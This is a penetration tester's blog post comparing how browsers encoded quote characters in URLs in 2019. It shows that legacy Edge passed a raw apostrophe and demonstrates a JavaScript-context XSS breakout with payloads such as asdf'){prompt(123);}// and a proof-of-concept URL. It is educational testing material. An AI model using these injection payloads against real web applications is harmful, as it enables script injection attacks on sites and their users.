One of my favorite things was how Internet Explorer handled ' and " via GET requests. Then came the pain of their XSS filtering. But as we say goodbye to Internet Explorer, we say hello to Edge.

At the end of the article is a URL to copy and paste into each browser.

**_Video of the test:_**

https://github.com/awillard1/Pen-Test-Tools/blob/master/TestFiles/browsers-xss-by-apos.mp4

As of 3/4/2019 this is how browsers send the "' data via a GET request in a URL query string on Windows.

Our payload sent via a simple query string of "'

1. Chrome: %22%27
2. Firefox: %22%27
3. **Edge: %22'**
4. Opera: %22%27
5. Internet Explorer: "'
6. Safari iPhone10x: %22%27
7. Android Chrome (Samsung): %22%27

That is right, Edge let us pass '

This is very important, because most web applications today are Ajax based. 

```javascript
if ('asdf'==ProcessTheGetParameterHere){}
```
Let's say it renders
```javascript
if ('asdf'=='asdf'){}
```
That can't be good, so fire up Edge and pass asdf'
```javascript
if ('asdf'=='asdf''){}
```
Sweet that is great.
Edge also lets us pass (){};// 

We then send asdf'){prompt(123);}//
```javascript
if ('asdf'=='asdf'){prompt(123);}//'){}
```

In the application tested, Edge did not care that we broke the JavaScript. It didn't care we added a simple function. The basic JavaScript executed.

Do not forget to attempt to break out of functions and don't just test in 1 browser.

This is not encompassing of how all the browsers work with characters. That should be a learning opportunity to discover other bypasses. It is important to also understand how browsers and web applications handle all sorts of characters and encodings.

## Try It
Using various browsers see what happens. Then try Microsoft Edge (older non chrome based browser; will not work in chrome based MS Edge).

```
https://www.aswsec.com/pub-release/js/poc.php?s=a'){alert(123)};//
```